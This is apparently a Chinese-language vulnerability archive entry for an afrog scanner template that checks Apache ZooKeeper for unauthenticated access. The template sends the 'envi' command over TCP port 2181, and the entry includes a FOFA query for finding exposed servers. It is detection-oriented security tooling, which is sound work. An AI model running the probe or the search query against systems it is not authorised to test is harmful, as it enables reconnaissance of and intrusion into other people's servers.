---
title: 'zookeeper-unauth: Apache ZooKeeper - Unauthenticated Access'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache ZooKeeper
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/zookeeper-unauth.yaml
biupoc_url: https://poc.biu.life/ti/qB7AZAjnO2zhmAPJqhb316ICYMXGuxJkeRO19w7fkvlU9d6O9UtHNdODxAC7OgH_4XQD5PdZXnB3NnhqkmHW8IHTXMVy6xrRzOdc3w
references:
- https://www.acunetix.com/vulnerabilities/web/apache-zookeeper-unauthorized-access-vulnerability/
- https://github.com/yingshang/CybersecurityNote_en/blob/master/Security%20Vulnerability/unauthorized%20vulnerability/Unauthorized%20Access%20Vulnerability%20in%20ZooKeeper.md
- https://hackerone.com/reports/154369
- https://zookeeper.apache.org/security.html
- https://nvd.nist.gov/vuln/detail/cve-2023-44981
- https://www.sentinelone.com/vulnerability-database/cve-2026-24281/
- https://zookeeper.apache.org/doc/r3.8.5/zookeeperAdmin.html
---

# zookeeper-unauth: Apache ZooKeeper - Unauthenticated Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qB7AZAjnO2zhmAPJqhb316ICYMXGuxJkeRO19w7fkvlU9d6O9UtHNdODxAC7OgH_4XQD5PdZXnB3NnhqkmHW8IHTXMVy6xrRzOdc3w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache ZooKeeper
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache ZooKeeper was able to be accessed without any required authentication.fofa: port="2181" && protocol="zookeeper"

## PoC

```yaml
id: zookeeper-unauth

info:
  name: Apache ZooKeeper - Unauthenticated Access
  author: pdteam
  severity: high
  verified: true
  description: |-
    Apache ZooKeeper was able to be accessed without any required authentication.
    fofa: port="2181" && protocol="zookeeper"
  reference:
    - https://zookeeper.apache.org/security.html
  tags: network,zookeeper,unauth

set:
  hostname: request.url.host
  host: request.url.domain
rules:
  r0:
    request:
      type: tcp
      host: "{{hostname}}"
      data: "envi\r\nquit\r\n"
    expression: response.raw.bcontains(b'zookeeper.version') && response.raw.bcontains(b'Environment')
  r1:
    request:
      type: tcp
      host: "{{host}}:2181"
      data: "envi\r\nquit\r\n"
    expression: response.raw.bcontains(b'zookeeper.version') && response.raw.bcontains(b'Environment')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_zookeeper-unauth-apache-zookeeper-unauthenticated-access.yaml`](../../pocs/2025/2025_zookeeper-unauth-apache-zookeeper-unauthenticated-access.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/zookeeper-unauth.yaml
- https://www.acunetix.com/vulnerabilities/web/apache-zookeeper-unauthorized-access-vulnerability/
- https://github.com/yingshang/CybersecurityNote_en/blob/master/Security%20Vulnerability/unauthorized%20vulnerability/Unauthorized%20Access%20Vulnerability%20in%20ZooKeeper.md
- https://hackerone.com/reports/154369
- https://zookeeper.apache.org/security.html
- https://nvd.nist.gov/vuln/detail/cve-2023-44981
- https://www.sentinelone.com/vulnerability-database/cve-2026-24281/
- https://zookeeper.apache.org/doc/r3.8.5/zookeeperAdmin.html
